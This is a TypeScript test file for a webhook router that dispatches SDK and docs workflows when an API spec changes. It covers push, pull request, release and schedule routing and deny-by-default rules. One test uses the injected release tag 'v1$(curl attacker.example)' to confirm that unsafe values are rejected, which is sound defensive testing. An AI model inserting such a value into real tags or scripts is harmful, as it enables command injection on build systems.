import { describe, expect, it } from "vitest";
import { type InstallationsConfig } from "../src/config.js";
import { parseWebhook, type WebhookEvent } from "../src/events.js";
import { type Decision, type DispatchPlan, eventForTarget, pathTouchesSpec, planSchedule, route } from "../src/route.js";
import { exampleConfig, fixture, type Payload, setPath } from "./fixtures.js";

function parsed(event: string, payload: Payload): WebhookEvent {
  const result = parseWebhook(event, payload);
  if (!result.ok) throw new Error(result.reason);
  return result.event;
}

function decide(event: string, payload: Payload, options: { config?: InstallationsConfig; uninstalled?: boolean } = {}): Decision {
  return route(parsed(event, payload), {
    config: options.config ?? exampleConfig(),
    deliveryId: "11111111-2222-4333-8444-555555555555",
    isUninstalled: () => options.uninstalled ?? false,
  });
}

function plan(decision: Decision): DispatchPlan {
  if (decision.kind !== "dispatch") throw new Error(`expected dispatch, got ${JSON.stringify(decision)}`);
  return decision.plan;
}

describe("spec push", () => {
  it("fans out to every SDK and docs workflow and checks the spec commit", () => {
    const result = plan(decide("push", fixture("push-spec")));
    expect(result.trigger).toBe("spec_push");
    expect(result.dispatchId).toBe("push-4242-8d4e2c0f5b1a");
    expect(result.check).toEqual({ repo: "acme/api", headSha: "8d4e2c0f5b1a3c7d9e2f4a6b8c0d1e3f5a7b9c1d" });
    expect(result.targets).toEqual([
      { repo: "acme/sdk-typescript", role: "sdk", workflow: "lockstep.yml", ref: null },
      { repo: "acme/sdk-python", role: "sdk", workflow: "lockstep.yml", ref: "main" },
      { repo: "acme/docs", role: "docs", workflow: "lockstep-docs.yml", ref: null },
    ]);
    const input = eventForTarget(result, result.targets[1] as DispatchPlan["targets"][number]);
    expect(input).toEqual({
      v: 1,
      trigger: "spec_push",
      dispatch_id: "push-4242-8d4e2c0f5b1a",
      delivery_id: "11111111-2222-4333-8444-555555555555",
      spec: { repo: "acme/api", sha: "8d4e2c0f5b1a3c7d9e2f4a6b8c0d1e3f5a7b9c1d", ref: "main", paths: ["openapi.yaml"] },
      pull_request: null,
      release: null,
      target: { repo: "acme/sdk-python", role: "sdk", workflow: "lockstep.yml" },
    });
  });

  it("ignores a push that does not touch a spec path", () => {
    const payload = fixture("push-spec");
    setPath(payload, "commits.0.modified", ["README.md"]);
    expect(decide("push", payload)).toEqual({ kind: "ignore", reason: "push does not touch a spec path" });
  });

  it("dispatches when the payload cannot list every changed path", () => {
    const payload = fixture("push-spec");
    const commit = (payload.commits as Payload[])[0] as Payload;
    setPath(payload, "commits", Array.from({ length: 2048 }, () => ({ ...commit, modified: ["README.md"] })));
    expect(decide("push", payload).kind).toBe("dispatch");
  });

  it("dispatches a push whose listed commits cannot show what changed: force push, new branch, empty list", () => {
    // A force push that rewinds the branch can roll the spec back while
    // listing no commit, or only commits that never touched it.
    const rewound = setPath(setPath(fixture("push-spec"), "commits", []), "forced", true);
    expect(decide("push", rewound).kind).toBe("dispatch");
    const forced = setPath(setPath(fixture("push-spec"), "commits.0.modified", ["README.md"]), "forced", true);
    expect(decide("push", forced).kind).toBe("dispatch");
    const created = setPath(setPath(fixture("push-spec"), "commits.0.modified", ["README.md"]), "created", true);
    expect(decide("push", created).kind).toBe("dispatch");
    expect(decide("push", setPath(fixture("push-spec"), "commits", [])).kind).toBe("dispatch");
  });

  it("ignores pushes to another branch and branch deletions", () => {
    expect(decide("push", setPath(fixture("push-spec"), "ref", "refs/heads/feature")).kind).toBe("ignore");
    expect(decide("push", setPath(fixture("push-spec"), "ref", "refs/tags/v1.0.0")).kind).toBe("ignore");
    const deleted = setPath(fixture("push-spec"), "deleted", true);
    expect(decide("push", deleted)).toEqual({ kind: "ignore", reason: "branch deletion" });
  });

  it("ignores a push to an SDK repository", () => {
    const payload = fixture("push-spec");
    setPath(payload, "repository.full_name", "acme/sdk-python");
    expect(decide("push", payload)).toEqual({ kind: "ignore", reason: "push to a sdk repository is not routed" });
  });
});

describe("deny by default", () => {
  it("denies a repository the installation config does not name", () => {
    const decision = decide("push", fixture("push-unlisted-repo"));
    expect(decision).toMatchObject({ kind: "deny", reason: "unknown_repository", installationId: 4242, repo: "acme/internal-tools" });
  });

  it("denies an installation the operator has not configured", () => {
    const payload = setPath(fixture("push-spec"), "installation.id", 999);
    expect(decide("push", payload)).toMatchObject({ kind: "deny", reason: "unknown_installation", installationId: 999 });
  });

  it("denies a delivery that carries no installation", () => {
    const payload = fixture("push-spec");
    delete payload.installation;
    expect(decide("push", payload)).toMatchObject({ kind: "deny", reason: "missing_installation" });
  });

  it("denies an installation the account removed even while the config still lists it", () => {
    expect(decide("push", fixture("push-spec"), { uninstalled: true })).toMatchObject({ kind: "deny", reason: "uninstalled" });
  });

  it("denies a release whose tag could break out of a shell script", () => {
    const payload = setPath(fixture("release-published"), "release.tag_name", "v1$(curl attacker.example)");
    expect(decide("release", payload)).toMatchObject({ kind: "deny", reason: "unsafe_value" });
  });
});

describe("spec pull request", () => {
  it("runs the spec repo pull request workflow from the spec branch and checks the head commit", () => {
    const result = plan(decide("pull_request", fixture("pull-request-synchronize")));
    expect(result.trigger).toBe("spec_pull_request");
    expect(result.dispatchId).toBe("pr-4242-12-c0ffee000000-6113728f27ae");
    expect(result.targets).toEqual([{ repo: "acme/api", role: "spec", workflow: "lockstep-pr.yml", ref: "main" }]);
    expect(result.check).toEqual({ repo: "acme/api", headSha: "c0ffee0000000000000000000000000000000012" });
    expect(result.shared.pull_request).toEqual({
      number: 12,
      head_sha: "c0ffee0000000000000000000000000000000012",
      base_sha: "6113728f27ae82c7b1a177c8d03f9e96e0adf246",
      base_ref: "main",
      from_fork: false,
    });
  });

  it("runs again when an unchanged head is reopened against a base that moved", () => {
    const first = plan(decide("pull_request", fixture("pull-request-synchronize")));
    const reopened = setPath(setPath(fixture("pull-request-synchronize"), "action", "reopened"), "pull_request.base.sha", "b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2b2");
    expect(plan(decide("pull_request", reopened)).dispatchId).not.toBe(first.dispatchId);
  });

  it("denies a pull request from a fork unless the installation allows it", () => {
    expect(decide("pull_request", fixture("pull-request-fork"))).toMatchObject({ kind: "deny", reason: "fork_pull_request" });
    const config = exampleConfig();
    (config.installations[0] as { forkPullRequests: string }).forkPullRequests = "allow";
    expect(plan(decide("pull_request", fixture("pull-request-fork"), { config })).shared.pull_request?.from_fork).toBe(true);
  });

  it("treats a pull request whose fork was deleted as a fork", () => {
    const payload = setPath(fixture("pull-request-synchronize"), "pull_request.head.repo", null);
    expect(decide("pull_request", payload)).toMatchObject({ kind: "deny", reason: "fork_pull_request" });
  });

  it("ignores closed pull requests and pull requests against another branch", () => {
    expect(decide("pull_request", setPath(fixture("pull-request-synchronize"), "action", "closed")).kind).toBe("ignore");
    expect(decide("pull_request", setPath(fixture("pull-request-synchronize"), "pull_request.base.ref", "release-1.x")).kind).toBe("ignore");
  });
});

describe("SDK release", () => {
  it("runs the fleet workflow in the spec repo", () => {
    const result = plan(decide("release", fixture("release-published")));
    expect(result.dispatchId).toBe("release-4242-99001");
    expect(result.check).toBeNull();
    expect(result.targets).toEqual([{ repo: "acme/api", role: "spec", workflow: "lockstep-fleet.yml", ref: "main" }]);
    expect(result.shared.release).toEqual({ repo: "acme/sdk-python", tag: "v2.4.0", id: 99001, prerelease: false });
  });

  it("ignores releases outside SDK repositories and drafts", () => {
    expect(decide("release", setPath(fixture("release-published"), "repository.full_name", "acme/docs")).kind).toBe("ignore");
    expect(decide("release", setPath(fixture("release-published"), "release.draft", true)).kind).toBe("ignore");
    expect(decide("release", setPath(fixture("release-published"), "action", "created")).kind).toBe("ignore");
  });
});

describe("workflow_run", () => {
  it("routes a completed dispatched run to a status refresh", () => {
    expect(decide("workflow_run", fixture("workflow-run-completed"))).toEqual({
      kind: "run_completed",
      installationId: 4242,
      repo: "acme/sdk-typescript",
      runId: 9000001,
    });
  });

  it("ignores runs the App did not start and runs that have not finished", () => {
    expect(decide("workflow_run", setPath(fixture("workflow-run-completed"), "workflow_run.event", "push")).kind).toBe("ignore");
    expect(decide("workflow_run", setPath(fixture("workflow-run-completed"), "action", "in_progress")).kind).toBe("ignore");
  });
});

describe("schedule", () => {
  it("plans one fleet run per scheduled installation, keyed by the cron minute", () => {
    const tick = Date.parse("2026-11-17T06:00:30Z") / 1000;
    const plans = planSchedule(exampleConfig(), tick, () => false);
    expect(plans.map((item) => [item.dispatchId, item.targets])).toEqual([
      ["schedule-4242-202611170600", [{ repo: "acme/api", role: "spec", workflow: "lockstep-fleet.yml", ref: "main" }]],
    ]);
    expect(planSchedule(exampleConfig(), tick, () => true)).toEqual([]);
  });
});

describe("spec path matching", () => {
  it("matches the file itself, files under a directory, and nothing else", () => {
    expect(pathTouchesSpec("openapi.yaml", "openapi.yaml")).toBe(true);
    expect(pathTouchesSpec("openapi.yaml.bak", "openapi.yaml")).toBe(false);
    expect(pathTouchesSpec("spec/users.yaml", "spec")).toBe(true);
    expect(pathTouchesSpec("spec/users.yaml", "spec/")).toBe(true);
    expect(pathTouchesSpec("specs/users.yaml", "spec")).toBe(false);
  });
});

describe("payload parsing", () => {
  it("rejects a payload missing a field routing needs instead of guessing", () => {
    const payload = fixture("push-spec");
    delete payload.after;
    expect(parseWebhook("push", payload)).toEqual({ ok: false, reason: "after is not a string" });
    expect(parseWebhook("push", setPath(fixture("push-spec"), "after", "not-a-sha"))).toEqual({ ok: false, reason: "after is not a commit SHA" });
  });

  it("reads the push time from repository.pushed_at epoch seconds", () => {
    const event = parsed("push", fixture("push-spec"));
    expect(event.kind === "push" && event.occurredAt).toBe(Date.parse("2026-11-17T09:00:00Z") / 1000);
  });
});
